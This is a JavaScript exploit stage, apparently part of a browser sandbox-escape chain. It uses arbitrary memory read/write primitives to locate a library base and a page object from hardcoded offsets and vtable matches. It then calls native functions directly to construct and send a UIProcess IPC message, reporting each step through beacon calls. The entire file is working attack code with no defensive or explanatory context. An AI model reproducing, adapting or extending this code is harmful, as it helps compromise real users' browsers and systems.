// probe510 — confirm the async send path with an EMPTY 0x55a body (no appenders).
// The UIProcess 0x55a decoder fails on the first read and returns; no allocation.
const MSG = 0x55a;
let S = 0, enc = 0;
let base = 0n, WP = 0n, conn = 0n, pageID = 0n, pagePtr = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
    const map = u64at(WP + 0x78n);
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const pvt = base + 0x31bc320n, svt = base + 0x31bc398n;
    for (let i = 0; i <= mask && i < 0x400 && pageID === 0n; i++) {
      try {
        const key = u64at(map + BigInt(i * 16));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = u64at(map + BigInt(i * 16 + 8));
        if (val < 0x1000n) continue;
        if (u64at(val) === pvt && u64at(val + 0x20n) === svt) { pageID = key; pagePtr = val; }
      } catch (e) {}
    }
  } catch (e) { beacon('P510RERR', String(e)); }
}
function poc_prepare() {
  recon();
  S = malloc(8); write64(S, 0n);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P510R', `pageID=0x${pageID.toString(16)}|page=0x${pagePtr.toString(16)}|conn=0x${conn.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ address: Number(base) + 0x325e70, args: [0x240, 0, 0, 0, 0, 0], tag: 'malloc' }, ER];
  if (R === 1) {
    for (let i = 0; i < 0x240; i++) write8(enc + i, 0);
    return [{ address: Number(base) + 0x710dc0, args: [enc, MSG, Number(pageID), 0, 0, 0], tag: 'ctor' }, ER];
  }
  if (R === 2) return [{ address: Number(base) + 0x7144d0, args: [Number(pagePtr) + 0x20, S, 0, 0, 0, 0], tag: 'send' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { enc = n(v[1]); if (enc > 0) write64(S, BigInt(enc)); beacon('P510M', `enc=0x${enc.toString(16)}`); return false; }
  if (R === 1) { beacon('P510A', `ctor=${n(v[1])}`); return false; }
  if (R === 2) { beacon('P510B', `send=${n(v[1])}`); return false; }
  if (R === 3) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P510', `Sstar=0x${a.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
